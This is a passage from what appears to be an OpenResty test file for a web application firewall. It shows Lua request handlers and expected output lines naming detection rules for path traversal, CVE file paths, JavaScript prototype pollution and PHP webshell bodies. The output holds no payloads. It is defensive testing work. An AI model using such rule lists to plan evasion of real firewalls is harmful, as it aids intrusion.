            q.body = (ngx.req.get_body_data() or ""):sub(1, 32768)
            q.facts = ngx.var.cfm_body_facts
            ngx.print(decide(q, { line = q.body ~= "" and ngx.var.cfm_waf_hits or nil, wide = 32768 }), "\n")
        }
    }
    location /jb {
        cfm_body on;
        client_body_buffer_size 64k;
        content_by_lua_block {
            ngx.req.read_body()
            local q = this()
            q.query, q.cookie, q.budget, q.read = ngx.var.args or "", "", 8192, 32768
            q.body = (ngx.req.get_body_data() or ""):sub(1, 32768)
            q.facts = ngx.var.cfm_body_facts
            ngx.print(decide(q, { line = q.body ~= "" and ngx.var.cfm_waf_hits or nil, wide = 32768 }), "\n")
        }
    }
--- request
GET /t
--- response_body
POST 0 head=1 cleared=1/1/0 105/1/600/WAF_TRAVERSAL_FIELD:FILE
POST 0 head=1 cleared=1/1/0 105/1/600/WAF_TRAVERSAL_FIELD:CLIMB
POST 0 head=1 cleared=1/1/0 10047/1/600/WAF_CVE:FILE_PATH
POST 0 head=1 cleared=1/1/0 10048/1/600/WAF_CVE:GUEST
POST 0 head=1 cleared=5/1/0 303/5/10/WAF_JS_PROTO:T303
POST 0 head=1 cleared=5/1/0 404/5/10/WAF_PHP_WEBSHELL_BODY:T404
PUT 0 head=1 cleared=5/1/0 303/5/10/WAF_JS_PROTO:T303
PUT 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:PUT:404 note:448=method=PUT as_post=404:T404 len=7
DELETE 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:DELETE:303 note:448=method=DELETE as_post=303:T303 len=7
DELETE 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:DELETE:404 note:448=method=DELETE as_post=404:T404 len=7
GET 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:GET:303 note:448=method=GET as_post=303:T303 len=7
GET 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:GET:404 note:448=method=GET as_post=404:T404 len=7
DELETE 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:DELETE:105 note:448=method=DELETE as_post=105:CLIMB len=16
GET 0 head=0 cleared=0/0/0
GET 0 head=1 cleared=5/1/0 303/5/10/WAF_JS_PROTO:T303
DELETE 0 head=0 cleared=0/0/0
DELETE 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:DELETE:303 note:448=method=DELETE as_post=303:T303 len=32768
DELETE 0 head=1 cleared=1/1/0 448/1/600/WAF_BODY_METHOD:DELETE:404 note:448=method=DELETE as_post=404:T404 len=7
POST 0 head=1 cleared=5/1/0 404/5/10/WAF_PHP_WEBSHELL_BODY:T404
--- no_error_log
[error]
